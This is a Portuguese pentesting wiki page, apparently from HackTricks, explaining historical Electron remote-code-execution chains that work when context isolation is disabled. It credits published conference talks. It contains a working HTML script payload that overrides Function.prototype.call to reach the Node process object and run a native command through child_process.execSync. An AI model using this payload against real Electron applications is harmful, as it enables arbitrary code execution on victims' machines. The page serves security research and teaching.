# RCE por isolamento de contexto no Electron via código interno

{{#include ../../banners/hacktricks-training.md}}

Estes são **padrões históricos de exploração** para aplicações Electron que executavam conteúdo não confiável no renderer sem isolamento de contexto. O isolamento de contexto está ativado por padrão desde o Electron 12 e continua sendo uma configuração de segurança recomendada.<sup>[[1]](#references)</sup> Os detalhes internos variam conforme a versão do Electron e do Node.js, portanto reproduza uma cadeia usando as versões incluídas na aplicação-alvo.

## Exemplo 1: sobrescrevendo `Function.prototype.call`

Este exemplo vem de uma apresentação de Masato Kinugawa na CureCon.<sup>[[2]](#references)</sup>

Na versão histórica afetada do Electron, o código interno do ASAR registrava um listener de `exit` do processo. Como o código da página e o código interno do Electron compartilhavam protótipos JavaScript quando o isolamento de contexto estava desativado, o código do renderer podia substituir `Function.prototype.call` antes da execução do listener interno.<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```javascript
process.on("exit", function () {
  for (let p in cachedArchives) {
    if (!hasProp.call(cachedArchives, p)) continue
    cachedArchives[p].destroy()
  }
})
```

![Caminho de código interno de asar.js do Electron usado no exemplo de RCE via contextIsolation](<../../images/image (1070).png>)

O listener foi despachado pelo mecanismo de eventos do Node.js. A página original apontava para um caminho desatualizado, `bin/events.js`; o código-fonte ativo do mesmo commit histórico fica em `lib/events.js`.<sup>[[5]](#references)</sup>

![Caminho de código de events.js do Node alcançado pela cadeia de RCE via contextIsolation do Electron](<../../images/image (793).png>)

Neste caminho, `self` é o objeto `process` do Node.js:

![RCE via contextIsolation do Electron por meio de código interno do Electron - Exemplo 1: Onde "self" é o objeto process do Node](<../../images/image (700).png>)

O objeto `process` histórico expunha um caminho para `require`:

```
process.mainModule.require
```

Como o dispatcher do listener invocou o handler com o objeto process, sobrescrever call poderia recuperar esse objeto e executar um comando nativo:

```html
<script>
  Function.prototype.call = function (process) {
    process.mainModule.require("child_process").execSync("calc")
  }
  location.reload() // Trigger the listener during navigation
</script>
```

## Exemplo 2: prototype pollution

A apresentação ElectroVolt demonstra outra cadeia histórica que obtém um objeto `require` por meio de prototype pollution.<sup>[[4]](#references)</sup>

Leak:

<figure><img src="../../images/image (279).png" alt=""><figcaption></figcaption></figure>

Exploit:

<figure><img src="../../images/image (89).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Documentação do Electron - Isolamento de contexto](https://www.electronjs.org/docs/latest/tutorial/context-isolation)
- [2] [Electron: Explorando a falta de isolamento de contexto - CureCon](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=41)
- [3] [Código-fonte histórico do Electron - lib/common/asar.js](https://github.com/electron/electron/blob/664c184fcb98bb5b4b6b569553e7f7339d3ba4c5/lib/common/asar.js#L30-L36)
- [4] [ElectroVolt: Pwning aplicativos desktop populares enquanto revela novas superfícies de ataque no Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [5] [Código-fonte histórico do Node.js - despacho de listeners em `lib/events.js`](https://github.com/nodejs/node/blob/8a44289089a08b7b19fa3c4651b5f1f5d1edd71b/lib/events.js#L156-L231)

{{#include ../../banners/hacktricks-training.md}}
